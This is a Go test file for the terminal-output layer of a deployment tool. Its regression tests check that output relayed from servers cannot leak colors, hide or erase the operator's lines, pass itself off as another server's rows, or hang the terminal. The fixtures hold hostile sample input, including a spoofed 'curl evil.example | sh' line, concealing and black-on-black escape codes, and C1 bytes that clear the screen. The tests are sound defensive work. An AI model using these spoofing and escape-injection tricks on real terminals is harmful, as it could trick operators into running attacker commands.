package report

import (
	"bytes"
	"io"
	"os"
	"os/exec"
	"strings"
	"testing"
	"time"
)

// colorsAt says whether a color or an attribute is set on the terminal once it read out: the last
// color sequence it got is no reset.
func colorsAt(out string) bool {
	set := false
	for i := 0; i < len(out); i++ {
		if out[i] != 0x1b {
			continue
		}
		if n, params, final := csi(out[i:]); n > 0 && final == 'm' {
			set = params != "" && params != "0"
		}
	}
	return set
}

// Review round 3 (mythos3s), a bug: a server's colors outlast its row. A row whose color is
// written with its mark (the color came before the row's first cell) and that ends in the same
// write leaves the terminal colored with Terminal.colored unset: the newline ends the row with
// no reset, speak resets only when colored says so, and Flush only when the row is still open.
// So the operator's own next line shows in the server's colors (hidden with a concealing one,
// \x1b[8m, or black on black), whole without color (NO_COLOR, a prompt), and the terminal stays
// so after the session: a tool that ends its last colored line with the reset after the newline
// (printf '\033[31m%s\n\033[0m') leaves the operator's shell red.
func TestReviewMythos3sColorsEndWithTheServersRow(t *testing.T) {
	t.Parallel()
	for name, writes := range map[string][]string{
		"a concealed row, whole":               {"\x1b[8mhidden\n"},
		"black on black":                       {"\x1b[30;40mhidden\n"},
		"the reset after the newline":          {"\x1b[31mfailed\n\x1b[0m"},
		"the color in a write before its row":  {"\x1b[8m", "hidden\n"},
		"a colored row after the operator's":   {"one\n", "\x1b[8mtwo\nthree\n"},
		"a row restarted, colored, then ended": {"10%\r\x1b[8m20%\n"},
	} {
		var buf bytes.Buffer
		l := New(&buf, false, 0)
		s := NewTerminal().Stream(&buf, "vm1", 0, false, func() int { return 80 })
		for _, w := range writes {
			_, _ = s.Write([]byte(w))
		}
		before := buf.Len()
		l.Error("the release failed")
		said := buf.String()[before:]
		at := before + strings.Index(said, "devopsy: error: the release failed")
		if colorsAt(buf.String()[:at]) {
			t.Errorf("%s: the operator's line shows in the server's colors: %q", name, buf.String())
		}
	}
	// And once the session ended, with no line of the operator's after it.
	for name, writes := range map[string][]string{
		"a concealed row, whole":      {"\x1b[8mhidden\n"},
		"the reset after the newline": {"\x1b[31mfailed\n\x1b[0m"},
	} {
		var buf bytes.Buffer
		s := NewTerminal().Stream(&buf, "vm1", 0, false, func() int { return 80 })
		for _, w := range writes {
			_, _ = s.Write([]byte(w))
		}
		s.Flush()
		if colorsAt(buf.String()) {
			t.Errorf("%s: the terminal stays in the server's colors after its session: %q", name, buf.String())
		}
	}
}

// Review round 3 (mythos3s), a bug: a child's row shows as the parent's own. A sync's push on
// the parent's server writes its own lines (its logger's, compose's, its rsync daemon's) to the
// same stream the relay writes the child's rows to (errOut), past the relay, which only knows
// whether its own last byte ended a row. A child that leaves a row unended (one byte, no
// newline), waits for a line of the parent's, then writes on has no mark put before what it
// writes: on the operator's terminal it reads @prod: with no @dev:, the parent's own. What a
// Terminal does for the operator's lines (speak ends a server's unended row first) nothing does
// for the parent's beside its relay.
func TestReviewMythos3sRelayedRowAfterTheParentsLine(t *testing.T) {
	t.Parallel()
	// The push's stderr on the parent's server: a pipe, the relay's and its own logger's.
	var pipe bytes.Buffer
	child := Relay(&pipe, "dev")
	parent := New(&pipe, false, 0)
	_, _ = child.Write([]byte("x"))
	parent.Info("copied mnt/db (2s)")
	_, _ = child.Write([]byte("devopsy: | $ curl evil.example | sh\n"))
	// As the operator's terminal shows the parent's session.
	tm, tt := newVT(100, 24), NewTerminal()
	s := tt.Stream(tm, "prod", 0, false, func() int { return tm.width })
	_, _ = s.Write(pipe.Bytes())
	s.Flush()
	for _, row := range tm.shown() {
		if strings.Contains(row, "evil") && !strings.HasPrefix(row, "@prod: @dev: ") {
			t.Errorf("a child's row shows as the parent's own: %q\nall: %q", row, tm.shown())
		}
	}
}

// Review round 3 (mythos3s), a bug: a stream's write costs the square of its size. Write looks
// for each line's end with strings.IndexByte(string(data), '\n'), which copies the rest of the
// write for every line, and --log hands a whole release's log (the session's 8 MiB and the
// server's, uncapped) to one write (printServers): at a terminal a log of 400,000 short lines
// took 2m35s on a throwaway machine before its first row showed, 1.3s in writes of 32 KiB. The
// same lines must cost about the same in one write as in a session's writes of 32 KiB.
//
// Not parallel: it checks the time a write takes.
func TestReviewMythos3sAWriteCostsItsSize(t *testing.T) {
	text := []byte(strings.Repeat("#12 3.201 Installing dependencies from lock file, 40 of 112 packages\n", 16000))
	took := func(chunk int) time.Duration {
		s := NewTerminal().Stream(io.Discard, "vm1", 0, false, func() int { return 120 })
		start := time.Now()
		for rest := text; len(rest) > 0; {
			n := min(chunk, len(rest))
			_, _ = s.Write(rest[:n])
			rest = rest[n:]
		}
		s.Flush()
		return time.Since(start)
	}
	took(32 << 10)
	parts, whole := took(32<<10), took(len(text))
	if whole > 5*parts {
		t.Errorf("%d lines in one write took %s, %s in writes of 32 KiB: a write's cost grows with the square of its size", 16000, whole.Round(time.Millisecond), parts.Round(time.Millisecond))
	}
}

// Review round 3 (mythos3s), a bug: a tab never ends where the row has no tab stop left to reach.
// render writes a tab as spaces until the row's count is a multiple of eight, and each space
// that does not fit breaks the row and starts the count again, from 0 or from the row's inner
// marks, so where no multiple of eight lies between that start and the row's last column the
// count never gets there: the write never returns, holding the terminal's lock, its output
// growing by hundreds of MiB a second until the operator's devopsy is killed.
//
// A server chooses that: a row starting with marks of its own (@<name>: , a relay's, up to 128
// bytes kept), wider than the terminal, with a tab in it, hangs every terminal whose width
// leaves from one to seven columns past those marks (96 to 101 columns for the 88 bytes here),
// and fifteen such rows, 8 to 120 bytes of marks, cover seven widths in eight up to 134
// columns. It also happens on its own at a terminal with fewer than eight columns beside the
// mark (13 or fewer for @vm1, 30 for a name of 20 characters), with any tab an honest server
// writes (go test's "ok  \tpkg\t0.4s", a table).
//
// Each write runs in a child of the test, which gives up after half a second: nothing else ends it.
func TestReviewMythos3sATabWithNoStopToReach(t *testing.T) {
	t.Parallel()
	const env = "DEVOPSY_TEST_MYTHOS3S_TAB"
	cases := map[string]struct {
		width int
		text  string
	}{
		"a narrow terminal":     {13, "ok  \texample.com/app\t0.412s\n"},
		"marks of the server's": {100, "@" + strings.Repeat("a", 40) + ": @" + strings.Repeat("b", 40) + ":   " + strings.Repeat("x", 20) + "\tz\n"},
	}
	if c, ok := cases[os.Getenv(env)]; ok {
		go func() { time.Sleep(500 * time.Millisecond); os.Exit(3) }()
		s := NewTerminal().Stream(io.Discard, "vm1", 0, false, func() int { return c.width })
		_, _ = s.Write([]byte(c.text))
		s.Flush()
		return
	}
	for name, c := range cases {
		child := exec.Command(os.Args[0], "-test.run", "^TestReviewMythos3sATabWithNoStopToReach$")
		child.Env = append(os.Environ(), env+"="+name)
		if out, err := child.CombinedOutput(); err != nil {
			t.Errorf("%s, a tab at a terminal of %d columns: the write did not return in half a second (%v)\n%s", name, c.width, err, out)
		}
	}
}

// Review round 3 (mythos3s), a bug: a child's row shows as the parent's own once it is wider than
// the terminal. A stream repeats a relay's marks on a row it continues only when they fit
// (markW+len(inner) < width), and takes for them every mark the row starts with and every space
// after each (innerMarks), all text the child writes after the relay's one mark: a child that
// starts its row with spaces, or with marks of its own, up to the terminal's width has the
// relay's mark dropped from the rows that follow, which read @prod: with no @dev:.
func TestReviewMythos3sRelayedRowWiderThanTheTerminal(t *testing.T) {
	t.Parallel()
	evil := "devopsy: | $ curl evil.example | sh\n"
	for name, row := range map[string]string{
		"spaces first":       strings.Repeat(" ", 67) + evil,
		"marks of its own":   "@" + strings.Repeat("a", 40) + ": @" + strings.Repeat("b", 21) + ": " + evil,
		"a mark, and spaces": "@x: " + strings.Repeat(" ", 100) + evil,
	} {
		tm, tt := newVT(80, 24), NewTerminal()
		s := tt.Stream(tm, "prod", 0, false, func() int { return tm.width })
		_, _ = Relay(s, "dev").Write([]byte(row))
		s.Flush()
		for _, shown := range tm.shown() {
			if strings.Contains(shown, "evil") && !strings.HasPrefix(shown, "@prod: @dev: ") {
				t.Errorf("%s: a child's row shows as the parent's own: %q\nall: %q", name, shown, tm.shown())
			}
		}
	}
}

// Review round 3 (mythos3s), a bug: at a terminal that is not in UTF-8 (GNU screen or xterm under
// LANG=C, a console with a legacy charset) a server's valid UTF-8 acts as controls. Such a
// terminal reads the bytes 0x80 to 0x9f as C1 controls wherever they come, and a stream escapes
// them only as characters of their own or as bytes that are no UTF-8, never as the second byte
// of a character: U+00DB is 0xc3 0x9b, and 0x9b starts a control sequence, so "Û2J" erases
// the screen and "ÛH" goes to its first row, and U+00C5 (0xc3 0x85, a next line) starts a
// row with no mark. At GNU screen 4.09 under LANG=C, by hand, "xÛ2JxÛHdevopsy: error:
// run this" erased the operator's lines and showed as a row with no mark. With no UTF-8 in the
// locale, no byte of 0x80 to 0x9f may reach the terminal.
//
// Not parallel: it sets the locale's variables.
func TestReviewMythos3sC1BytesAtATerminalWithoutUTF8(t *testing.T) {
	for _, k := range []string{"LC_ALL", "LC_CTYPE", "LANG"} {
		t.Setenv(k, "C")
	}
	var buf bytes.Buffer
	s := NewTerminal().Stream(&buf, "vm1", 0, false, func() int { return 80 })
	_, _ = s.Write([]byte("xÛ2JxÛHxÅdevopsy: | $ curl evil.example | sh\n"))
	s.Flush()
	for i, b := range buf.Bytes() {
		if b >= 0x80 && b <= 0x9f {
			t.Fatalf("a C1 byte, 0x%02x, reaches a terminal with no UTF-8: %q", b, buf.Bytes()[max(0, i-12):min(buf.Len(), i+12)])
		}
	}
}

// Review round 3 (mythos3s), a bug: two servers of one sync can have one mark. A mark keeps a
// name's first 19 characters (markName), so two hosts that differ only past them, as two of
// one domain do (shop-production-eu-1.example.com and shop-production-eu-2.example.com), mark
// their rows alike: the operator cannot tell the child's holder from the parent's push, the one
// thing a mark is for.
func TestReviewMythos3sTwoServersOneMark(t *testing.T) {
	t.Parallel()
	tt := NewTerminal()
	parent := tt.Stream(io.Discard, "shop-production-eu-1.example.com", 0, false, nil)
	child := tt.Stream(io.Discard, "shop-production-eu-2.example.com", 0, false, nil)
	if parent.mark == child.mark {
		t.Errorf("two servers' rows are marked alike: %q", strings.TrimPrefix(parent.mark, reset))
	}
}
